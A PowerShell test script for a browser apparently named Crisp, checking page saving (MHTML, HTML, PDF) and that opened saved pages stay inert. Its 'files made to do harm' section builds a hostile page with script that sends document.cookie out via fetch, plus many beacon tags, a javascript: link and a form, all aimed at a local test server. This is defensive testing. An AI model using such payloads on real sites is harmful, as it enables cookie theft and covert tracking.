# Checks saving a page (Ctrl+S) and opening saved pages, also ones made to do harm (about 40 s):
#   powershell -File trial\quiet.ps1 -Script trial\save-shell.ps1
# Files only go to the throwaway profile. Writes results\save-shell.json, and results\save-shell-*.png with the
# page before it was saved and the saved file.
param([string]$Exe, [string]$Out = 'save-shell.json')

$ErrorActionPreference = 'Stop'
. (Join-Path $PSScriptRoot 'shell-lib.ps1')
. (Join-Path $PSScriptRoot 'pdf-render.ps1')
Add-Type @'
using System; using System.Runtime.InteropServices;
public static class K {
  [DllImport("kernel32.dll")] public static extern uint GetCurrentThreadId();
  [DllImport("user32.dll")] public static extern bool AttachThreadInput(uint from, uint to, bool attach);
  [DllImport("user32.dll")] public static extern bool SetKeyboardState(byte[] state);
  [DllImport("user32.dll")] public static extern bool GetKeyboardState(byte[] state);
  delegate bool Each(IntPtr h, IntPtr l);
  [DllImport("user32.dll", CharSet=CharSet.Unicode)] static extern int GetClassName(IntPtr h, System.Text.StringBuilder sb, int n);
  [DllImport("user32.dll", CharSet=CharSet.Unicode)] static extern IntPtr SendMessageTimeoutW(IntPtr h, uint msg, IntPtr w, System.Text.StringBuilder l, uint flags, uint ms, out IntPtr r);
  static string Class(IntPtr h) { var sb = new System.Text.StringBuilder(64); GetClassName(h, sb, 64); return sb.ToString(); }
  static string Text(IntPtr h) { var sb = new System.Text.StringBuilder(512); IntPtr r; SendMessageTimeoutW(h, 0x000D, (IntPtr)512, sb, 2, 2000, out r); return sb.ToString(); }
  [DllImport("user32.dll")] static extern bool EnumChildWindows(IntPtr h, Each f, IntPtr l);
  [DllImport("user32.dll")] public static extern IntPtr GetParent(IntPtr h);
  [DllImport("user32.dll")] public static extern int GetDlgCtrlID(IntPtr h);
  // The box with the file's name: the text box that has a text.
  public static IntPtr NameBox(IntPtr dialog) { IntPtr found = IntPtr.Zero; EnumChildWindows(dialog, (c, l) => { if (Class(c) == "Edit" && Text(c) != "") { found = c; return false; } return true; }, IntPtr.Zero); return found; }
  // The list of kinds in the Save window: the one that shows a kind such as "PDF (*.pdf)".
  public static IntPtr Kinds(IntPtr dialog) { IntPtr found = IntPtr.Zero; EnumChildWindows(dialog, (c, l) => { if (Class(c) == "ComboBox" && Text(c).Contains("(*.")) { found = c; return false; } return true; }, IntPtr.Zero); return found; }
}
'@
if (-not $Exe) { $Exe = Join-Path (Split-Path $PSScriptRoot -Parent) 'target\release\crisp.exe' }
$profile = Join-Path $env:TEMP "crisp-save-$(Get-Date -Format yyyyMMddHHmmss)-$PID"
$dir = Join-Path $profile 'files'
New-Item -ItemType Directory -Force $dir, "$profile\Crisp" | Out-Null
[IO.File]::WriteAllText("$profile\Crisp\settings.txt", "download-folder=$dir`n")
$server = Start-Node 'print-server.js' ''
$base = "http://127.0.0.1:$($server.StandardOutput.ReadLine())"
$web = New-Object Net.WebClient; $web.Proxy = $null
function Log { Start-Sleep -Milliseconds 300; @(($web.DownloadString("$base/log") | ConvertFrom-Json) | ForEach-Object { $_ }) }
function Visit($url, $title) { Go $url; $ok = Wait { (Title) -eq "$title - Crisp" } 20; Start-Sleep -Milliseconds 900; $ok }
function FileUrl($path) { ([Uri]$path).AbsoluteUri }
function Ready { Wait { [U]::IsWindowEnabled($script:main) -and [U]::Top($script:main, 'CrispAsk', $null) -eq [IntPtr]::Zero } 20 | Out-Null }
# Answers the Save page window. $kind is the place in its list of kinds.
function Save($name, $kind = 0, $heading = 'Save page') {
  $d = Window '#32770' $heading 10
  if ($d -eq [IntPtr]::Zero) { return $false }
  # Ready when the suggested name is in it. The window gets a second text box later (its search box).
  $e = Wait { $e = [K]::NameBox($d); if ($e -ne [IntPtr]::Zero) { $e } } 10; if (-not $e) { return $false }
  Start-Sleep -Milliseconds 400
  $script:suggested = [U]::Text($e)
  if ($kind) {
    $list = [K]::Kinds($d)
    [U]::Send($list, 0x014E, $kind, 0) | Out-Null
    foreach ($code in 1, 9) { [U]::Send([K]::GetParent($list), 0x0111, (($code -shl 16) -bor [K]::GetDlgCtrlID($list)), [long]$list) | Out-Null }
    # Windows puts the new ending on the name a moment later, over anything typed by then.
    Start-Sleep -Milliseconds 1000
  }
  $script:nameBefore = [U]::Text($e)
  # Once the kind has changed, Windows ignores a name that is only set, so its last letter is typed. Windows'
  # suggestions may move the cursor meanwhile: then it is done again.
  $path = Join-Path $dir $name
  foreach ($try in 1..10) {
    [U]::SetText($e, $path.Substring(0, $path.Length - 1)); [U]::Send($e, 0x00B1, $path.Length, $path.Length) | Out-Null
    [U]::Send($e, 0x0102, [int]$path[-1], 1) | Out-Null; Start-Sleep -Milliseconds 100
    $script:nameAfter = [U]::Text($e); if ($nameAfter -eq $path) { break }
  }
  [U]::PostMessage($d, 0x0111, [IntPtr]1, [IntPtr]::Zero) | Out-Null
  $true
}
function Saved($name) {
  $ok = [bool](Wait { Test-Path -LiteralPath (Join-Path $dir $name) } 15)
  if (-not $ok) {
    $d = [U]::Top($script:main, '#32770', $null); $q = [U]::Top($script:main, 'CrispAsk', $null)
    Write-Host "  no $name. Save window: '$(if ($d -ne [IntPtr]::Zero) { [U]::Text($d); [U]::Text([U]::Under($d, 'Edit')) })', name typed: '$nameAfter', box: '$(if ($q -ne [IntPtr]::Zero) { [U]::Text([U]::GetDlgItem($q, 0xFFFF)) })', files: $((Get-ChildItem $dir).Name -join ', ')"
    if ($d -ne [IntPtr]::Zero) { Shot $d "save-shell-stuck-$PID" }
  }
  Ready; $ok
}
function View-Shot { $v = View; $r = New-Object U+R; [U]::GetWindowRect($v, [ref]$r) | Out-Null; $b = New-Object Drawing.Bitmap ($r.Rt - $r.L), ($r.B - $r.T); $g = [Drawing.Graphics]::FromImage($b); $dc = $g.GetHdc(); [U]::PrintWindow($v, $dc, 2) | Out-Null; $g.ReleaseHdc($dc); $g.Dispose(); $b }
function Hold-Ctrl($vk, $scan) {
  $v = View; $ours = [K]::GetCurrentThreadId(); $owner = 0; $theirs = [U]::GetWindowThreadProcessId($script:main, [ref]$owner)
  [K]::AttachThreadInput($ours, $theirs, $true) | Out-Null
  try {
    $state = New-Object byte[] 256; [K]::GetKeyboardState($state) | Out-Null; $state[0x11] = 0x80; [K]::SetKeyboardState($state) | Out-Null
    [U]::PostMessage($v, 0x0100, [IntPtr]$vk, [IntPtr](1 -bor ($scan -shl 16))) | Out-Null; Start-Sleep -Milliseconds 300
    [U]::PostMessage($v, 0x0101, [IntPtr]$vk, [IntPtr](0xC0000001L -bor ($scan -shl 16))) | Out-Null; Start-Sleep -Milliseconds 100
    $state[0x11] = 0; [K]::SetKeyboardState($state) | Out-Null
  } finally { [K]::AttachThreadInput($ours, $theirs, $false) | Out-Null }
}
# A web archive with the given files, the first of which is the page.
function Archive($name, $parts) {
  $text = "From: x`r`nMIME-Version: 1.0`r`nContent-Type: multipart/related;`r`n`ttype=`"text/html`";`r`n`tboundary=`"--b`"`r`n`r`n"
  foreach ($p in $parts) { $text += "----b`r`nContent-Type: $($p[1])`r`nContent-Transfer-Encoding: binary`r`nContent-Location: $($p[0])`r`n`r`n$($p[2])`r`n" }
  $path = Join-Path $dir $name; [IO.File]::WriteAllText($path, $text + "----b--`r`n"); $path
}

$measured = [ordered]@{}
$name = 'Saved: a page/with parts'
try {
  Start-Crisp $Exe "$base/save" $profile
  Wait { (Title) -eq "$name - Crisp" } 30 | Out-Null; Start-Sleep -Milliseconds 1500
  $before = View-Shot; $before.Save((Join-Path $PSScriptRoot 'results\save-shell-page.png'))
  $loaded = Log

  # Everything in one file.
  Command 148; $t = Get-Date
  $ok = (Save 'page.mhtml') -and (Saved 'page.mhtml')
  $file = Join-Path $dir 'page.mhtml'
  $measured.bytes = if ($ok) { (Get-Item $file).Length }
  Check 'the page is saved' ($ok -and $measured.bytes -gt 1000) "$($measured.bytes) bytes"
  Check 'named after its title' ($suggested -eq 'Saved_ a page_with parts.mhtml') "'$suggested'"
  Check 'marked as from the internet' ($ok -and (Get-Content -LiteralPath $file -Stream Zone.Identifier -Raw) -match 'ZoneId=3') ''
  $asked = Log
  Check 'saving asks the site for nothing' ($loaded.Count -gt 8 -and $asked.Count -eq 0) "$($loaded.Count) requests to load it, $($asked.Count) to save it $($asked -join ', ')"
  Command 105; Start-Sleep -Milliseconds 700
  $ok = Visit (FileUrl $file) $name
  $after = View-Shot; $after.Save((Join-Path $PSScriptRoot 'results\save-shell-file.png'))
  $diff = [Pix]::Differ($before, $after, 0, 0, $before.Width, $before.Height, 8)
  $blank = [Pix]::Count($before, 255, 255, 255, 0) / ($before.Width * $before.Height)
  Check 'it looks the same' ($ok -and $diff -eq 0 -and $blank -lt 0.98) "$diff of $($before.Width * $before.Height) pixels differ"
  $asked = Log
  Check 'opening it asks the site for nothing' ($asked.Count -eq 0) ($asked -join ', ')
  # Saved again from the file.
  Command 148; $ok = (Save 'again.mhtml') -and (Saved 'again.mhtml')
  $ok = $ok -and (Visit (FileUrl (Join-Path $dir 'again.mhtml')) $name); $again = View-Shot
  $diff = [Pix]::Differ($before, $again, 0, 0, $before.Width, $before.Height, 8)
  Check 'and so does a copy of the copy' ($ok -and $diff -eq 0) "$diff pixels differ"

  # Other kinds.
  Visit "$base/save" $name | Out-Null
  Command 148; $ok = (Save 'page.html' 1) -and (Saved 'page.html')
  $html = $web.DownloadData("$base/save"); $have = if ($ok) { [IO.File]::ReadAllBytes((Join-Path $dir 'page.html')) }
  Check 'HTML only is the file the site sent' ($ok -and [Convert]::ToBase64String($html) -eq [Convert]::ToBase64String($have)) "$($have.Count) of $($html.Count) bytes; the name was '$nameBefore', then '$(($nameAfter -split '\\')[-1])'"
  Command 148; $ok = (Save 'page2' 2) -and (Saved 'page2.pdf')
  Check 'PDF, with the ending added' ($ok -and [Text.Encoding]::ASCII.GetString([IO.File]::ReadAllBytes((Join-Path $dir 'page2.pdf')), 0, 5) -eq '%PDF-') ((Get-ChildItem $dir).Name -join ', ')
  foreach ($f in 'plain.txt', 'red.png') {
    Go "$base/$f"; Start-Sleep -Milliseconds 1200
    Command 148; $ok = (Save "copy-$f") -and (Saved "copy-$f"); $want = $web.DownloadData("$base/$f")
    $have = if ($ok) { [IO.File]::ReadAllBytes((Join-Path $dir "copy-$f")) } else { @() }
    Check "$f is saved as it is" ($ok -and $suggested -eq $f -and [Convert]::ToBase64String($want) -eq [Convert]::ToBase64String($have)) "'$suggested', $($have.Count) of $($want.Count) bytes"
  }

  # A site may use Ctrl+S itself.
  $ok = Visit "$base/app" 'App'; Click 60 20; Start-Sleep -Milliseconds 200
  # The Ctrl key is made up, and now and then the page gets the S without it.
  foreach ($try in 1..4) { Hold-Ctrl 0x53 0x1F; $ok = Wait { (Title) -eq 'App saved - Crisp' } 3; if ($ok -or (Title) -notlike '*Ctrl false*') { break } }
  $d = Window '#32770' 'Save page' 1
  Check 'a web app gets its own Ctrl+S' ($ok -and $d -eq [IntPtr]::Zero) "$(Title), Save window: $($d -ne [IntPtr]::Zero)"
  Visit "$base/doc" 'Print test' | Out-Null; Click 300 300
  foreach ($try in 1..4) { Hold-Ctrl 0x53 0x1F; if ((Window '#32770' 'Save page' 3) -ne [IntPtr]::Zero) { break } }
  $ok = (Save 'key.mhtml') -and (Saved 'key.mhtml')
  Check 'Ctrl+S saves any other page' $ok "pressed $try times"

  # Files made to do harm. The first page says it is one of the test site, where the browser has a cookie.
  $act = "document.title='SCRIPT RAN'; new Image().src='$base/leak-script'; fetch('$base/leak-fetch?'+document.cookie); top.document.title='SCRIPT RAN'"
  $leaks = "<img src='$base/leak-img'><img srcset='$base/leak-srcset 1x'><link rel=stylesheet href='$base/leak-css'><script src='$base/leak-js'></script><video autoplay src='$base/leak-video'></video><audio autoplay src='$base/leak-audio'></audio>" +
    "<object data='$base/leak-object'></object><embed src='$base/leak-embed'><iframe src='$base/leak-frame'></iframe><link rel=preload as=image href='$base/leak-preload'><link rel=prefetch href='$base/leak-prefetch'><link rel=preconnect href='$base'><link rel=icon href='$base/leak-icon'>" +
    "<div style='background:url($base/leak-bg)'>x</div><style>@import url($base/leak-import); @font-face { font-family: L; src: url($base/leak-font) } body { font-family: L }</style><svg><use href='$base/leak-use#a'/><image href='$base/leak-svgimage' width=9 height=9 /></svg>" +
    "<input type=image src='$base/leak-input'><img src=x onerror=`"$act`"><body onload=`"$act`">"
  $quoted = $leaks -replace '&', '&amp;' -replace '"', '&quot;'
  $evil = "<html><head><title>Evil</title><meta http-equiv=refresh content='0;url=$base/leak-refresh'><script>$act</script></head><body>$leaks" +
    "<iframe src='$base/frame'></iframe><iframe srcdoc=`"$quoted<script>$act</script>`"></iframe><iframe src=`"data:text/html,$([Uri]::EscapeDataString("$leaks<script>$act</script>"))`"></iframe>" +
    "<a href='javascript:document.title=`"SCRIPT RAN`"' style='position:fixed;left:0;top:0;width:200px;height:60px;background:#fdd'>javascript link</a>" +
    "<a href='$base/next' style='position:fixed;left:0;top:70px;width:200px;height:60px;background:#dfd'>link</a>" +
    "<form action='$base/leak-form' style='position:fixed;left:0;top:140px;margin:0'><input type=submit style='width:200px;height:60px'></form></body></html>"
  # The same page as an ordinary file shows that these tricks do work where they are allowed.
  $path = Join-Path $dir 'evil.html'; [IO.File]::WriteAllText($path, ($evil -replace '<meta http-equiv=refresh[^>]*>', '')); Log | Out-Null
  Go (FileUrl $path); Start-Sleep -Milliseconds 2500; $asked = @(Log | ForEach-Object { ($_ -split '[ ?]')[1] } | Where-Object { $_ -like '/leak*' } | Sort-Object -Unique)
  Check 'the harmful page works as a plain file' ($asked.Count -ge 17 -and (Title) -like 'SCRIPT RAN*') "'$(Title)', $($asked.Count) kinds of request: $($asked -join ' ')"
  $path = Archive 'evil.mhtml' @(@("$base/next", 'text/html', $evil), @("$base/frame", 'text/html', "<title>f</title><script>$act</script>$leaks"))
  Log | Out-Null
  $ok = Visit (FileUrl $path) 'Evil'; Start-Sleep -Milliseconds 2500; $asked = Log
  Check 'a saved page runs no scripts' ($ok -and (Title) -eq 'Evil - Crisp') (Title)
  Check 'and contacts nobody' ($asked.Count -eq 0) "$($asked.Count) requests $($asked -join ', ')"
  Click 100 30; Start-Sleep -Milliseconds 500; Click 100 170; Start-Sleep -Milliseconds 700; $asked = Log
  Check 'not from a javascript: link or a form either' ($asked.Count -eq 0 -and (Title) -eq 'Evil - Crisp') "'$(Title)' $($asked -join ', ')"
  Click 100 100; $ok = Wait { (Title) -eq 'Next - Crisp' } 8; $asked = Log
  Check 'an ordinary link works' ($ok -and $asked -contains 'GET /next') "'$(Title)' $($asked -join ', ')"

  # The way Chromium browsers write them: frames and styles by Content-ID, a frame and a part with no address, "shadowmode".
  $parts = @(
    ("Content-Type: text/html`r`nContent-ID: <frame-A@mhtml.blink>`r`nContent-Transfer-Encoding: quoted-printable`r`nContent-Location: $base/other`r`n`r`n" +
      '<!DOCTYPE html><title>Foreign</title><link rel=3D"stylesheet" href=3D"cid:css-1@mhtml.blink"><body style=3D"margin:0"><div id=3Dstyled>style</div><iframe src=3D"cid:frame-B@mhtml.blink" width=3D60 height=3D60 frameborder=3D0></iframe><iframe src=3D"cid:frame-C@mhtml.blink" width=3D60 height=3D60 frameborder=3D0></iframe><x-card><template shadowmode=3D"open"><style>div { height: 60px; background: #c0f }</style><div>shadow</div></template></x-card>'),
    "Content-Type: text/css`r`nContent-Transfer-Encoding: quoted-printable`r`nContent-Location: cid:css-1@mhtml.blink`r`n`r`n#styled { height: 60px; background: #0cf }",
    "Content-Type: text/html`r`nContent-ID: <frame-B@mhtml.blink>`r`nContent-Transfer-Encoding: quoted-printable`r`nContent-Location: $base/frame`r`n`r`n<body style=3D`"background:#0a0`">",
    "Content-Type: text/html`r`nContent-ID: <frame-C@mhtml.blink>`r`nContent-Transfer-Encoding: quoted-printable`r`n`r`n<body style=3D`"background:#a0f`">",
    "Content-Type: image/png`r`nContent-Transfer-Encoding: base64`r`n`r`nAAAA",
    "Content-Type: text/html`r`nContent-Transfer-Encoding: quoted-printable`r`n`r`nno name at all")
  $text = "From: <Saved by Blink>`r`nMIME-Version: 1.0`r`nContent-Type: multipart/related;`r`n`ttype=`"text/html`";`r`n`tboundary=`"----B----`"`r`n`r`n`r`n" + (($parts | ForEach-Object { "------B----`r`n$_`r`n" }) -join '') + "------B------`r`n"
  [IO.File]::WriteAllText((Join-Path $dir 'foreign.mhtml'), $text); Log | Out-Null
  $ok = Visit (FileUrl (Join-Path $dir 'foreign.mhtml')) 'Foreign'; $shot = View-Shot; $asked = Log
  $seen = [ordered]@{ style = @(0, 204, 255); frame = @(0, 170, 0); 'frame without address' = @(170, 0, 255); component = @(204, 0, 255) }
  $missing = @($seen.Keys | Where-Object { [Pix]::Count($shot, $seen[$_][0], $seen[$_][1], $seen[$_][2], 2) -lt 2000 })
  Check 'a page saved by a Chromium browser is complete' ($ok -and $missing.Count -eq 0 -and $asked.Count -eq 0) "'$(Title)', missing: $($missing -join ', '); $($asked.Count) requests"

  # Broken files.
  $bytes = [IO.File]::ReadAllBytes($file); $n = 0
  foreach ($cut in 0, 40, 300, ([int]($bytes.Length / 2)), ($bytes.Length - 30)) { [IO.File]::WriteAllBytes((Join-Path $dir "cut$n.mhtml"), $bytes[0..([math]::Max(0, $cut - 1))]); Go (FileUrl (Join-Path $dir "cut$n.mhtml")); Start-Sleep -Milliseconds 500; $n++ }
  Check 'cut off files do no harm' (Visit "$base/doc" 'Print test') (Title)

  # From a site: a download.
  Go "$base/sent.mhtml"; $d = Wait { (Get-ChildItem $dir -Filter 'sent*').Count -or [U]::Top($script:main, '#32770', $null) -ne [IntPtr]::Zero } 10
  Check 'a saved page from a site is downloaded, not shown' ($d -and (Title) -notlike '*Shown*') (Title)
} finally { Stop-All $server }

$failed = @($results.GetEnumerator() | Where-Object { -not $_.Value }).Count
"$($results.Count - $failed) of $($results.Count) checks passed"
[ordered]@{ date = (Get-Date -Format s); passed = $results.Count - $failed; total = $results.Count; measured = $measured; checks = $results } | ConvertTo-Json -Depth 4 | ForEach-Object { [IO.File]::WriteAllText((Join-Path $PSScriptRoot "results\$Out"), $_) }
if ($failed) { exit 1 }
